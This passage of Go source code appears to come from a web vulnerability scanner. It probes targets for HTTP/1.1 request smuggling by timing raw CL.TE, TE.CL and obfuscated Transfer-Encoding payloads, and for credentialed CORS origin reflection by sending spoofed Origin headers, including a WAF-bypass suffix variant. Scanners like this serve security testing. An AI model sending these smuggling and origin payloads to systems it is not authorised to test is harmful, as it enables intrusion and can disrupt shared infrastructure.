func sendRawHTTP11Probe(ctx context.Context, client *http.Client, u *url.URL, rawWire string, timeout time.Duration) (int, time.Duration, error) {
	dialCtx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()
	conn, err := dialHTTP11DesyncConn(dialCtx, client, u)
	if err != nil {
		return 0, 0, err
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(timeout))
	t0 := time.Now()
	if _, err := io.WriteString(conn, rawWire); err != nil {
		return 0, time.Since(t0), err
	}
	br := bufio.NewReader(conn)
	resp, rerr := http.ReadResponse(br, &http.Request{Method: http.MethodPost})
	el := time.Since(t0)
	if rerr != nil {
		return 0, el, rerr
	}
	_ = resp.Body.Close()
	return resp.StatusCode, el, nil
}

func probeHTTP11RequestSmuggling(ctx context.Context, client *http.Client, targetURL string, probes *[]ProbeResult) (bool, string) {
	u, err := url.Parse(targetURL)
	if err != nil || u.Hostname() == "" || (u.Scheme != "http" && u.Scheme != "https") {
		return false, ""
	}
	reqPath := u.RequestURI()
	if reqPath == "" {
		reqPath = "/"
	}
	hostHdr := u.Host
	// Clean baseline timing request
	cleanReq := fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nConnection: close\r\nContent-Length: 2\r\n\r\n{}", reqPath, hostHdr)
	baseStatus, baseDur, baseErr := sendRawHTTP11Probe(ctx, client, u, cleanReq, 3*time.Second)
	if baseErr != nil || baseStatus == 0 {
		return false, ""
	}
	smuggleCases := []struct {
		name string
		wire string
		ctrl string
	}{
		{
			"http_desync_cl_te_timing",
			// Compare CL+TE differential against pure TE incomplete-chunk control:
			// compliant single-hop TE servers wait on BOTH (no CL/TE split), whereas a CL.TE proxy+backend
			// splits only when CL disagrees.
			fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nZ\r\nQ", reqPath, hostHdr),
			fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nZ\r\nQ", reqPath, hostHdr),
		},
		{
			"http_desync_te_cl_timing",
			// TE sends terminating chunk "0\r\n\r\n", CL declares 6 bytes (one extra byte);
			// single-hop TE servers complete immediately while TE-frontend + CL-backend hangs waiting.
			fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n", reqPath, hostHdr),
			"",
		},
		{
			"http_desync_obfuscated_te_timing",
			fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\nContent-Length: 6\r\nTransfer-Encoding: xchunked\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n", reqPath, hostHdr),
			"",
		},
	}
	for _, sc := range smuggleCases {
		st, el, serr := sendRawHTTP11Probe(ctx, client, u, sc.wire, 3500*time.Millisecond)
		timedOut := serr != nil && (strings.Contains(strings.ToLower(serr.Error()), "timeout") || strings.Contains(strings.ToLower(serr.Error()), "deadline"))
		anomalyDelay := baseDur < 600*time.Millisecond && el >= 2500*time.Millisecond && (timedOut || st == http.StatusRequestTimeout || st == http.StatusGatewayTimeout)
		if anomalyDelay && sc.ctrl != "" {
			// Reject single-hop RFC TE servers where an identical TE-only control ALSO waits for chunk terminator.
			cst, cel, cserr := sendRawHTTP11Probe(ctx, client, u, sc.ctrl, 3500*time.Millisecond)
			ctimedOut := cserr != nil && (strings.Contains(strings.ToLower(cserr.Error()), "timeout") || strings.Contains(strings.ToLower(cserr.Error()), "deadline"))
			if cel >= 2500*time.Millisecond && (ctimedOut || cst == http.StatusRequestTimeout || cst == http.StatusGatewayTimeout) {
				anomalyDelay = false
			}
		}
		if anomalyDelay {
			// Verify repeatability once before marking positive
			st2, el2, serr2 := sendRawHTTP11Probe(ctx, client, u, sc.wire, 3500*time.Millisecond)
			t2 := serr2 != nil && (strings.Contains(strings.ToLower(serr2.Error()), "timeout") || strings.Contains(strings.ToLower(serr2.Error()), "deadline"))
			hit := baseDur < 600*time.Millisecond && el2 >= 2500*time.Millisecond && (t2 || st2 == http.StatusRequestTimeout || st2 == http.StatusGatewayTimeout)
			*probes = append(*probes, ProbeResult{
				Name: sc.name, Injected: sc.name, Hit: hit,
				Detail: verdictText(hit, fmt.Sprintf("HTTP/1.1 CL/TE 差分走私探测连续两次触发延迟锁定 (baseline=%dms, probe1=%dms/%d, probe2=%dms/%d)", baseDur.Milliseconds(), el.Milliseconds(), st, el2.Milliseconds(), st2), "未复现走私延迟差异"),
			})
			if hit {
				return true, "HTTP/1.1 CL.TE/TE.CL desync differential confirmed"
			}
			continue
		}
		*probes = append(*probes, ProbeResult{
			Name: sc.name, Injected: sc.name, Hit: false,
			Detail: fmt.Sprintf("HTTP/1.1 desync baseline=%dms probe=%dms status=%d", baseDur.Milliseconds(), el.Milliseconds(), st),
		})
	}
	return false, ""
}

// RunCORS verifies arbitrary Origin reflection and null-origin trust combined with Access-Control-Allow-Credentials: true.
func RunCORS(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	var probes []ProbeResult
	evilOrigin := "https://evil-" + token + ".example.invalid"
	uParsed, _ := http.NewRequestWithContext(ctx, http.MethodGet, targetURL, nil)
	subOrigin := "https://sub.example.invalid"
	if uParsed != nil && uParsed.URL != nil && uParsed.URL.Hostname() != "" {
		subOrigin = "https://artex." + uParsed.URL.Hostname()
	}

	origins := []struct {
		name   string
		origin string
	}{
		{"arbitrary_origin_reflect", evilOrigin},
		{"null_origin_trust", "null"},
		{"subdomain_prefix_trust", subOrigin},
	}
	wafBlocked := false
	rateLimited := false
	for _, tc := range origins {
		s := spec
		if s.Headers == nil {
			s.Headers = map[string]string{}
		}
		hdrCopy := make(map[string]string, len(s.Headers)+1)
		for k, v := range s.Headers {
			hdrCopy[k] = v
		}
		hdrCopy["Origin"] = tc.origin
		s.Headers = hdrCopy
		st, _, hdr, _, err := doSpecProbe(ctx, client, targetURL, "", "", s)
		if st == http.StatusTooManyRequests {
			rateLimited = true
		}
		if st != 0 && isWAFBlockStatus(st) {
			wafBlocked = true
		}
		if err != nil || hdr == nil {
			continue
		}
		acao := strings.TrimSpace(hdr.Get("Access-Control-Allow-Origin"))
		acac := strings.EqualFold(strings.TrimSpace(hdr.Get("Access-Control-Allow-Credentials")), "true")
		hit := strings.EqualFold(acao, tc.origin) && acac
		probes = append(probes, ProbeResult{
			Name:     tc.name,
			Injected: "Origin: " + tc.origin,
			Hit:      hit,
			Detail:   verdictText(hit, fmt.Sprintf("Access-Control-Allow-Origin=%q 且 Allow-Credentials=true，存在跨域凭据窃取", acao), fmt.Sprintf("CORS 安全（ACAO=%q ACAC=%v）", acao, acac)),
		})
		if hit {
			return finalizeResultFlags(joinProbes("cors", token, probes, "CORS credentialed origin reflection confirmed"), wafBlocked, rateLimited)
		}
	}
	if uParsed != nil && uParsed.URL != nil && uParsed.URL.Hostname() != "" {
		suffixOrigin := "https://" + uParsed.URL.Hostname() + ".evil-" + token + ".example.invalid"
		s := withBypassHeaders(spec, map[string]string{"Origin": suffixOrigin})
		st, _, hdr, _, err := doSpecProbe(ctx, client, targetURL, "", "", s)
		if err == nil && hdr != nil {
			if st == http.StatusTooManyRequests {
				rateLimited = true
			}
			acao := strings.TrimSpace(hdr.Get("Access-Control-Allow-Origin"))
			acac := strings.EqualFold(strings.TrimSpace(hdr.Get("Access-Control-Allow-Credentials")), "true")
			hit := strings.EqualFold(acao, suffixOrigin) && acac
			probes = append(probes, ProbeResult{
				Name: "cors_suffix_waf_bypass", Injected: "Origin: " + suffixOrigin, Hit: hit,
				Detail: verdictText(hit, "域名后缀信任 Bypass 触发凭据级 CORS", "CORS 后缀变体安全"),
			})
			if hit {
				return finalizeResultFlags(joinProbes("cors", token, probes, "CORS suffix origin reflection confirmed"), wafBlocked, rateLimited)
			}
		}
	}
	return finalizeResultFlags(joinProbes("cors", token, probes, ""), wafBlocked, rateLimited)
}
